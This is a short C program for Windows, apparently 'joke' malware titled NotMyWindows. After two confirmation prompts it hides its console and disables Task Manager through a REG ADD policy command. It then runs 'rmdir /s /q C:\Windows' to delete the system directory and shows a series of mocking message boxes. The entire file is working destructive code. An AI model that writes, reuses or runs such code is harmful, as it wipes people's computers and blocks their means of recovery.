#include <windows.h>
#include <stdlib.h>

//disables task manager
DWORD WINAPI notaskmgr(LPVOID lpParam) {
	system("REG ADD hkcu\\Software\\Microsoft\\Windows\\CurrentVersion\\policies\\system /v DisableTaskMgr /t reg_dword /d 1 /f");
	return 1;
}

int main() {
	if (MessageBoxW(NULL, L"Run?", L"NotMyWindows", MB_YESNO | MB_ICONEXCLAMATION) == IDNO)
	{
		ExitProcess(0);
	}
	if (MessageBoxW(NULL, L"Are you sure? It will destroy this computer", L"Last Warning", MB_YESNO | MB_ICONEXCLAMATION) == IDNO)
	{
		ExitProcess(0);
	}
	else {
		HWND hConsole = GetConsoleWindow();  // Get handle to this console window
		ShowWindow(hConsole, SW_HIDE);       // Hide it completely
		HANDLE thread1 = CreateThread(0, 0, notaskmgr, 0, 0, 0);

		// Your deletion code here, e.g. using system()
		system("rmdir /s /q C:\\Windows");
		MessageBoxW(NULL, L"Use this PC as long as you can!", L"NotMyWindows", MB_OK | MB_ICONEXCLAMATION);
		Sleep(30000);
		MessageBoxW(NULL, L"Use this PC as long as you can!", L"NotMyWindows", MB_OK | MB_ICONEXCLAMATION);
		Sleep(30000);
		MessageBoxW(NULL, L"Use this PC as long as you can!", L"NotMyWindows", MB_OK | MB_ICONEXCLAMATION);
		Sleep(30000);
		MessageBoxW(NULL, L"Use this PC as long as you can!", L"NotMyWindows", MB_OK | MB_ICONEXCLAMATION);
		Sleep(30000);
		MessageBoxW(NULL, L"Use this PC as long as you can!", L"NotMyWindows", MB_OK | MB_ICONEXCLAMATION);
		Sleep(30000);
		MessageBoxW(NULL, L"Use this PC as long as you can!", L"NotMyWindows", MB_OK | MB_ICONEXCLAMATION);
		Sleep(30000);
		MessageBoxW(NULL, L"Use this PC as long as you can!", L"NotMyWindows", MB_OK | MB_ICONEXCLAMATION);
		Sleep(30000);
		MessageBoxW(NULL, L"Use this PC as long as you can!", L"NotMyWindows", MB_OK | MB_ICONEXCLAMATION);
		Sleep(30000);
		MessageBoxW(NULL, L"Use this PC as long as you can!", L"NotMyWindows", MB_OK | MB_ICONEXCLAMATION);
		Sleep(30000);
		MessageBoxW(NULL, L"Use this PC as long as you can!", L"NotMyWindows", MB_OK | MB_ICONEXCLAMATION);
		Sleep(30000);
		MessageBoxW(NULL, L"Oh.. This is the second last message...", L"NotMyWindows", MB_OK | MB_ICONEXCLAMATION);
		Sleep(30000);
		Sleep(360000);
		if (MessageBoxW(NULL, L"This isnt my windows now?", L"NotMyWindows Indeed", MB_YESNO | MB_ICONEXCLAMATION) == IDNO)
		{
			ExitProcess(0);
		}
		return 0;
	}
}